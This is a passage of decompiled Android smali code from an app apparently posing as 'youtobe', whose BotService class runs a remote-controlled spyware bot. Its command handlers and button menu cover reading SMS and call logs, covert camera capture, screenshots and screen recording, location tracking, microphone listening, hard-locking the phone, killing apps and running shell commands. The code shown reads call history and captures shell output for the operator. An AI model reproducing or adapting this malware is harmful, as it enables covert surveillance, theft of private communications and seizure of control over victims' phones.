    const/4 v3, 0x3

    goto :goto_232

    :sswitch_212
    const-string v1, "/devicelock"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_21b

    goto :goto_232

    :cond_21b
    const/4 v3, 0x2

    goto :goto_232

    :sswitch_21d
    const-string v1, "/unmute"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_226

    goto :goto_232

    :cond_226
    move v3, v2

    goto :goto_232

    :sswitch_228
    const-string v1, "/scroll"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_231

    goto :goto_232

    :cond_231
    move v3, v0

    :goto_232
    packed-switch v3, :pswitch_data_302

    .line 998
    const-string p0, "\ud83d\udd26"

    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-nez p0, :cond_25f

    const-string p0, "phone lock"

    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-nez p0, :cond_25f

    const-string p0, "hard lock"

    .line 999
    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-nez p0, :cond_25f

    const-string p0, "sound off"

    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-nez p0, :cond_25f

    const-string p0, "vibrate"

    .line 1000
    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-eqz p0, :cond_25e

    goto :goto_25f

    :cond_25e
    return v0

    :cond_25f
    :goto_25f
    :pswitch_25f
    return v2

    :sswitch_data_260
    .sparse-switch
        -0x7fd53844 -> :sswitch_228
        -0x7bd2b2df -> :sswitch_21d
        -0x7b686610 -> :sswitch_212
        -0x63ce9fb6 -> :sswitch_207
        -0x63333b1b -> :sswitch_1fc
        -0x5f9088d1 -> :sswitch_1f1
        -0x5d08402c -> :sswitch_1e6
        -0x51bb96d9 -> :sswitch_1db
        -0x4b2ff8a1 -> :sswitch_1cd
        -0x3f26753a -> :sswitch_1bf
        -0x3b8048c1 -> :sswitch_1b1
        -0x34b9e937 -> :sswitch_1a3
        -0x2866cf45 -> :sswitch_195
        -0x23f6a0dd -> :sswitch_187
        0x16ee1b -> :sswitch_179
        0x16fbd0 -> :sswitch_16b
        0x171d14 -> :sswitch_15d
        0x2c915da -> :sswitch_14f
        0x2c9a2c8 -> :sswitch_141
        0x2cbbadf -> :sswitch_133
        0x2ccdfe9 -> :sswitch_125
        0x10360081 -> :sswitch_117
        0x22cc2f9e -> :sswitch_109
        0x2d3db260 -> :sswitch_fb
        0x372da51b -> :sswitch_ed
        0x3be74f21 -> :sswitch_df
        0x3d2a83dd -> :sswitch_d1
        0x3f8379c5 -> :sswitch_c3
        0x5603b521 -> :sswitch_b5
        0x5613e13a -> :sswitch_a7
        0x569235dd -> :sswitch_99
        0x56bc8e40 -> :sswitch_8b
        0x56c0046b -> :sswitch_7d
        0x56ca5b58 -> :sswitch_6f
        0x56f61d10 -> :sswitch_61
        0x5a491230 -> :sswitch_53
        0x60abce72 -> :sswitch_45
        0x64ac2ea3 -> :sswitch_37
        0x6c684574 -> :sswitch_29
        0x7bddd55e -> :sswitch_1b
    .end sparse-switch

    :pswitch_data_302
    .packed-switch 0x0
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
        :pswitch_25f
    .end packed-switch
.end method

.method private isHubDevice()Z
    .registers 1

    .line 2754
    :try_start_0
    invoke-static {}, Lcom/youtobe/app/Relay;->isHub()Z

    move-result p0
    :try_end_4
    .catchall {:try_start_0 .. :try_end_4} :catchall_5

    return p0

    :catchall_5
    const/4 p0, 0x0

    return p0
.end method

.method private isLocalOnly(Ljava/lang/String;)Z
    .registers 6

    .line 917
    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0

    const-string v0, "\\s+"

    invoke-virtual {p0, v0}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object p0

    const/4 v0, 0x0

    aget-object p0, p0, v0

    .line 918
    invoke-virtual {p0}, Ljava/lang/String;->hashCode()I

    invoke-virtual {p0}, Ljava/lang/String;->hashCode()I

    move-result v1

    const/4 v2, 0x1

    const/4 v3, -0x1

    sparse-switch v1, :sswitch_data_176

    goto/16 :goto_160

    :sswitch_1b
    const-string v1, "/devices"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_25

    goto/16 :goto_160

    :cond_25
    const/16 v3, 0x18

    goto/16 :goto_160

    :sswitch_29
    const-string v1, "/geturl"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_33

    goto/16 :goto_160

    :cond_33
    const/16 v3, 0x17

    goto/16 :goto_160

    :sswitch_37
    const-string v1, "/botstatus"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_41

    goto/16 :goto_160

    :cond_41
    const/16 v3, 0x16

    goto/16 :goto_160

    :sswitch_45
    const-string v1, "/device"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_4f

    goto/16 :goto_160

    :cond_4f
    const/16 v3, 0x15

    goto/16 :goto_160

    :sswitch_53
    const-string v1, "/webhook"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_5d

    goto/16 :goto_160

    :cond_5d
    const/16 v3, 0x14

    goto/16 :goto_160

    :sswitch_61
    const-string v1, "/start"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_6b

    goto/16 :goto_160

    :cond_6b
    const/16 v3, 0x13

    goto/16 :goto_160

    :sswitch_6f
    const-string v1, "/lists"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_79

    goto/16 :goto_160

    :cond_79
    const/16 v3, 0x12

    goto/16 :goto_160

    :sswitch_7d
    const-string v1, "/everyone"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_87

    goto/16 :goto_160

    :cond_87
    const/16 v3, 0x11

    goto/16 :goto_160

    :sswitch_8b
    const-string v1, "/reconnect"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_95

    goto/16 :goto_160

    :cond_95
    const/16 v3, 0x10

    goto/16 :goto_160

    :sswitch_99
    const-string v1, "/menu"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_a3

    goto/16 :goto_160

    :cond_a3
    const/16 v3, 0xf

    goto/16 :goto_160

    :sswitch_a7
    const-string v1, "/list"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_b1

    goto/16 :goto_160

    :cond_b1
    const/16 v3, 0xe

    goto/16 :goto_160

    :sswitch_b5
    const-string v1, "/help"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_bf

    goto/16 :goto_160

    :cond_bf
    const/16 v3, 0xd

    goto/16 :goto_160

    :sswitch_c3
    const-string v1, "/use"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_cd

    goto/16 :goto_160

    :cond_cd
    const/16 v3, 0xc

    goto/16 :goto_160

    :sswitch_d1
    const-string v1, "/url"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_db

    goto/16 :goto_160

    :cond_db
    const/16 v3, 0xb

    goto/16 :goto_160

    :sswitch_df
    const-string v1, "/all"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_e9

    goto/16 :goto_160

    :cond_e9
    const/16 v3, 0xa

    goto/16 :goto_160

    :sswitch_ed
    const-string v1, "/adddevice"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_f7

    goto/16 :goto_160

    :cond_f7
    const/16 v3, 0x9

    goto/16 :goto_160

    :sswitch_fb
    const-string v1, "/restartbot"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_105

    goto/16 :goto_160

    :cond_105
    const/16 v3, 0x8

    goto/16 :goto_160

    :sswitch_109
    const-string v1, "/removedevice"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_112

    goto :goto_160

    :cond_112
    const/4 v3, 0x7

    goto :goto_160

    :sswitch_114
    const-string v1, "/settoken"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_11d

    goto :goto_160

    :cond_11d
    const/4 v3, 0x6

    goto :goto_160

    :sswitch_11f
    const-string v1, "/listmenu"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_128

    goto :goto_160

    :cond_128
    const/4 v3, 0x5

    goto :goto_160

    :sswitch_12a
    const-string v1, "/setuser"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_133

    goto :goto_160

    :cond_133
    const/4 v3, 0x4

    goto :goto_160

    :sswitch_135
    const-string v1, "/setpass"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_13e

    goto :goto_160

    :cond_13e
    const/4 v3, 0x3

    goto :goto_160

    :sswitch_140
    const-string v1, "/weburl"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_149

    goto :goto_160

    :cond_149
    const/4 v3, 0x2

    goto :goto_160

    :sswitch_14b
    const-string v1, "/status"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_154

    goto :goto_160

    :cond_154
    move v3, v2

    goto :goto_160

    :sswitch_156
    const-string v1, "/seturl"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_15f

    goto :goto_160

    :cond_15f
    move v3, v0

    :goto_160
    packed-switch v3, :pswitch_data_1dc

    .line 946
    const-string p0, "\ud83d\udcf1 devices"

    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-nez p0, :cond_175

    const-string p0, "connected device"

    invoke-virtual {p1, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-eqz p0, :cond_174

    goto :goto_175

    :cond_174
    return v0

    :cond_175
    :goto_175
    :pswitch_175
    return v2

    :sswitch_data_176
    .sparse-switch
        -0x7fb80944 -> :sswitch_156
        -0x7eed4f1f -> :sswitch_14b
        -0x78ecd576 -> :sswitch_140
        -0x774ba39c -> :sswitch_135
        -0x77491be2 -> :sswitch_12a
        -0x772f57d4 -> :sswitch_11f
        -0x71ea33fa -> :sswitch_114
        -0x4c9f2a77 -> :sswitch_109
        -0x13d23d39 -> :sswitch_fb
        -0xa466118 -> :sswitch_ed
        0x16d712 -> :sswitch_df
        0x1722e0 -> :sswitch_d1
        0x1722f8 -> :sswitch_c3
        0x2c71ff0 -> :sswitch_b5
        0x2c9014d -> :sswitch_a7
        0x2c9660e -> :sswitch_99
        0x14806008 -> :sswitch_8b
        0x495f029a -> :sswitch_7d
        0x565728c6 -> :sswitch_6f
        0x56be8993 -> :sswitch_61
        0x5b4c3368 -> :sswitch_53
        0x66afff45 -> :sswitch_45
        0x6971612a -> :sswitch_37
        0x6bcdcf48 -> :sswitch_29
        0x6f4fe9ce -> :sswitch_1b
    .end sparse-switch

    :pswitch_data_1dc
    .packed-switch 0x0
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
        :pswitch_175
    .end packed-switch
.end method

.method private isNetworkOnline()Z
    .registers 4

    const/4 v0, 0x1

    .line 619
    :try_start_1
    const-string v1, "connectivity"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p0

    check-cast p0, Landroid/net/ConnectivityManager;

    if-nez p0, :cond_c

    return v0

    .line 621
    :cond_c
    invoke-virtual {p0}, Landroid/net/ConnectivityManager;->getActiveNetwork()Landroid/net/Network;

    move-result-object v1

    const/4 v2, 0x0

    if-nez v1, :cond_14

    return v2

    .line 623
    :cond_14
    invoke-virtual {p0, v1}, Landroid/net/ConnectivityManager;->getNetworkCapabilities(Landroid/net/Network;)Landroid/net/NetworkCapabilities;

    move-result-object p0

    if-nez p0, :cond_1b

    return v2

    :cond_1b
    const/16 v1, 0xc

    .line 625
    invoke-virtual {p0, v1}, Landroid/net/NetworkCapabilities;->hasCapability(I)Z

    move-result p0
    :try_end_21
    .catchall {:try_start_1 .. :try_end_21} :catchall_22

    return p0

    :catchall_22
    return v0
.end method

.method private keyboardJson()Ljava/lang/String;
    .registers 1

    .line 4646
    const-string p0, "{\"keyboard\":[[{\"text\":\"\ud83d\udd14 Notification On\"},{\"text\":\"\ud83d\udd15 Notification Off\"}],[{\"text\":\"\ud83d\udcca Lists\"},{\"text\":\"\ud83d\udcac SMS 10\"},{\"text\":\"\ud83d\udcde Calls 10\"}],[{\"text\":\"\ud83e\udd33 Front\"},{\"text\":\"\ud83d\udcf7 Back\"},{\"text\":\"\ud83d\udcf8 Screenshot\"}],[{\"text\":\"\ud83d\uddbc Gallery\"},{\"text\":\"\ud83d\udd26 Flash\"},{\"text\":\"\ud83d\udccd Location\"}],[{\"text\":\"\ud83d\udcf3 Vibrate\"},{\"text\":\"\ud83d\udd07 Sound OFF\"},{\"text\":\"\ud83d\udd0a Sound\"}],[{\"text\":\"\ud83c\udfa5 Screen 5s\"},{\"text\":\"\ud83c\udfa5 Screen 30s\"},{\"text\":\"\ud83c\udfa5 Screen 1m\"}],[{\"text\":\"\ud83d\udce6 Apps\"},{\"text\":\"\ud83d\udd12 Phone Lock\"},{\"text\":\"\ud83d\udd13 Phone Unlock\"}],[{\"text\":\"\ud83d\udd10 Mobile Hard Lock\"},{\"text\":\"\ud83d\udd13 Hard Unlock\"}],[{\"text\":\"\ud83d\udce2 Popup Message\"},{\"text\":\"\u23f9 Popup Off\"}],[{\"text\":\"\ud83d\udd34 Live View\"},{\"text\":\"\u23f9 Live Stop\"}],[{\"text\":\"\ud83c\udfae Remote\"},{\"text\":\"\ud83c\udf99 Listen\"}],[{\"text\":\"/menu\"},{\"text\":\"\ud83d\udcf1 Devices\"},{\"text\":\"\ud83c\udf10 URL\"}]],\"resize_keyboard\":true}"

    return-object p0
.end method

.method private killApp(Ljava/lang/String;)Ljava/lang/String;
    .registers 4

    const-string v0, "\ud83d\uded1 Background theke kill pathano holo: "

    .line 3626
    :try_start_2
    const-string v1, "activity"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p0

    check-cast p0, Landroid/app/ActivityManager;

    .line 3627
    invoke-virtual {p0, p1}, Landroid/app/ActivityManager;->killBackgroundProcesses(Ljava/lang/String;)V

    .line 3628
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_19
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_19} :catch_1a

    return-object p0

    :catch_1a
    move-exception p0

    .line 3630
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c kill: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method static synthetic lambda$doScreenRecord$29([[BLjava/util/concurrent/CountDownLatch;[BLjava/lang/String;)V
    .registers 4

    const/4 p3, 0x0

    .line 3969
    aput-object p2, p0, p3

    .line 3970
    invoke-virtual {p1}, Ljava/util/concurrent/CountDownLatch;->countDown()V

    return-void
.end method

.method static synthetic lambda$listFiles$21(Ljava/io/File;Ljava/io/File;)I
    .registers 4

    .line 3064
    invoke-virtual {p0}, Ljava/io/File;->isDirectory()Z

    move-result v0

    invoke-virtual {p1}, Ljava/io/File;->isDirectory()Z

    move-result v1

    if-eq v0, v1, :cond_14

    .line 3065
    invoke-virtual {p0}, Ljava/io/File;->isDirectory()Z

    move-result p0

    if-eqz p0, :cond_12

    const/4 p0, -0x1

    return p0

    :cond_12
    const/4 p0, 0x1

    return p0

    .line 3066
    :cond_14
    invoke-virtual {p0}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/String;->compareToIgnoreCase(Ljava/lang/String;)I

    move-result p0

    return p0
.end method

.method static synthetic lambda$playAudioFile$22(Landroid/media/MediaPlayer;)V
    .registers 2

    .line 3527
    :try_start_0
    invoke-virtual {p0}, Landroid/media/MediaPlayer;->release()V
    :try_end_3
    .catchall {:try_start_0 .. :try_end_3} :catchall_3

    .line 3530
    :catchall_3
    sget-object v0, Lcom/youtobe/app/BotService;->voicePlayer:Landroid/media/MediaPlayer;

    if-ne v0, p0, :cond_a

    const/4 p0, 0x0

    sput-object p0, Lcom/youtobe/app/BotService;->voicePlayer:Landroid/media/MediaPlayer;

    .line 3531
    :cond_a
    const-string p0, "voice: play complete"

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void
.end method

.method static synthetic lambda$playAudioFile$23(Landroid/media/MediaPlayer;II)Z
    .registers 5

    .line 3534
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "voice: player error "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p1, "/"

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, p2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 3536
    :try_start_19
    invoke-virtual {p0}, Landroid/media/MediaPlayer;->release()V
    :try_end_1c
    .catchall {:try_start_19 .. :try_end_1c} :catchall_1c

    .line 3539
    :catchall_1c
    sget-object p1, Lcom/youtobe/app/BotService;->voicePlayer:Landroid/media/MediaPlayer;

    if-ne p1, p0, :cond_23

    const/4 p0, 0x0

    sput-object p0, Lcom/youtobe/app/BotService;->voicePlayer:Landroid/media/MediaPlayer;

    :cond_23
    const/4 p0, 0x1

    return p0
.end method

.method static synthetic lambda$runShell$24(Ljava/lang/Process;Ljava/lang/StringBuilder;)V
    .registers 5

    .line 3674
    :try_start_0
    new-instance v0, Ljava/io/BufferedReader;

    new-instance v1, Ljava/io/InputStreamReader;

    .line 3675
    invoke-virtual {p0}, Ljava/lang/Process;->getInputStream()Ljava/io/InputStream;

    move-result-object p0

    invoke-direct {v1, p0}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V

    invoke-direct {v0, v1}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 3677
    :goto_e
    invoke-virtual {v0}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object p0

    if-eqz p0, :cond_25

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->length()I

    move-result v1

    const/16 v2, 0xbb8

    if-ge v1, v2, :cond_25

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 p0, 0xa

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    goto :goto_e

    .line 3678
    :cond_25
    invoke-virtual {v0}, Ljava/io/BufferedReader;->close()V
    :try_end_28
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_28} :catch_28

    :catch_28
    return-void
.end method

.method static synthetic lambda$runShell$25(Ljava/lang/Process;Ljava/lang/StringBuilder;)V
    .registers 5

    .line 3684
    :try_start_0
    new-instance v0, Ljava/io/BufferedReader;

    new-instance v1, Ljava/io/InputStreamReader;

    .line 3685
    invoke-virtual {p0}, Ljava/lang/Process;->getErrorStream()Ljava/io/InputStream;

    move-result-object p0

    invoke-direct {v1, p0}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V

    invoke-direct {v0, v1}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 3687
    :goto_e
    invoke-virtual {v0}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object p0

    if-eqz p0, :cond_25

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->length()I

    move-result v1

    const/16 v2, 0x3e8

    if-ge v1, v2, :cond_25

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 p0, 0xa

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    goto :goto_e

    .line 3688
    :cond_25
    invoke-virtual {v0}, Ljava/io/BufferedReader;->close()V
    :try_end_28
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_28} :catch_28

    :catch_28
    return-void
.end method

.method static synthetic lambda$wifiReport$32(Landroid/net/wifi/ScanResult;Landroid/net/wifi/ScanResult;)I
    .registers 3

    .line 4507
    iget p1, p1, Landroid/net/wifi/ScanResult;->level:I

    const/4 v0, 0x4

    .line 4508
    invoke-static {p1, v0}, Landroid/net/wifi/WifiManager;->calculateSignalLevel(II)I

    move-result p1

    iget p0, p0, Landroid/net/wifi/ScanResult;->level:I

    .line 4509
    invoke-static {p0, v0}, Landroid/net/wifi/WifiManager;->calculateSignalLevel(II)I

    move-result p0

    .line 4507
    invoke-static {p1, p0}, Ljava/lang/Integer;->compare(II)I

    move-result p0

    return p0
.end method

.method private lastCalls(I)Ljava/lang/String;
    .registers 11

    .line 4400
    const-string v0, " "

    new-instance v1, Ljava/lang/StringBuilder;

    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\ud83d\udcde Shesh "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v3, " Call:\n"

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 4402
    :try_start_1a
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v3

    sget-object v4, Landroid/provider/CallLog$Calls;->CONTENT_URI:Landroid/net/Uri;

    const-string v8, "date DESC"

    const/4 v5, 0x0

    const/4 v6, 0x0

    const/4 v7, 0x0

    invoke-virtual/range {v3 .. v8}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object p0

    if-eqz p0, :cond_aa

    const/4 v2, 0x0

    .line 4406
    :goto_2c
    invoke-interface {p0}, Landroid/database/Cursor;->moveToNext()Z

    move-result v3

    if-eqz v3, :cond_91

    if-ge v2, p1, :cond_91

    add-int/lit8 v2, v2, 0x1

    .line 4408
    const-string v3, "type"

    invoke-interface {p0, v3}, Landroid/database/Cursor;->getColumnIndexOrThrow(Ljava/lang/String;)I

    move-result v3

    invoke-interface {p0, v3}, Landroid/database/Cursor;->getInt(I)I

    move-result v3

    const/4 v4, 0x2

    if-ne v3, v4, :cond_46

    .line 4409
    const-string v3, "\ud83d\udce4"

    goto :goto_4e

    :cond_46
    const/4 v4, 0x3

    if-ne v3, v4, :cond_4c

    .line 4410
    const-string v3, "\u274c"

    goto :goto_4e

    :cond_4c
    const-string v3, "\ud83d\udce5"

    .line 4411
    :goto_4e
    const-string v4, "\n#"

    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v3, "number"

    .line 4412
    invoke-interface {p0, v3}, Landroid/database/Cursor;->getColumnIndexOrThrow(Ljava/lang/String;)I

    move-result v3

    invoke-interface {p0, v3}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v3, "\n   "

    .line 4413
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance v3, Ljava/text/SimpleDateFormat;

    const-string v4, "dd MMM, hh:mm a"

    sget-object v5, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {v3, v4, v5}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v4, Ljava/util/Date;

    const-string v5, "date"

    .line 4416
    invoke-interface {p0, v5}, Landroid/database/Cursor;->getColumnIndexOrThrow(Ljava/lang/String;)I

    move-result v5

    .line 4415
    invoke-interface {p0, v5}, Landroid/database/Cursor;->getLong(I)J

    move-result-wide v5

    invoke-direct {v4, v5, v6}, Ljava/util/Date;-><init>(J)V

    invoke-virtual {v3, v4}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v3

    .line 4413
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_2c

    :cond_91
    if-nez v2, :cond_98

    .line 4418
    const-string p1, "(khali)"

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4419
    :cond_98
    invoke-interface {p0}, Landroid/database/Cursor;->close()V
    :try_end_9b
    .catch Ljava/lang/Exception; {:try_start_1a .. :try_end_9b} :catch_9c

    goto :goto_aa

    :catch_9c
    move-exception v0

    move-object p0, v0

    .line 4422
    const-string p1, "\u26a0\ufe0f "

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

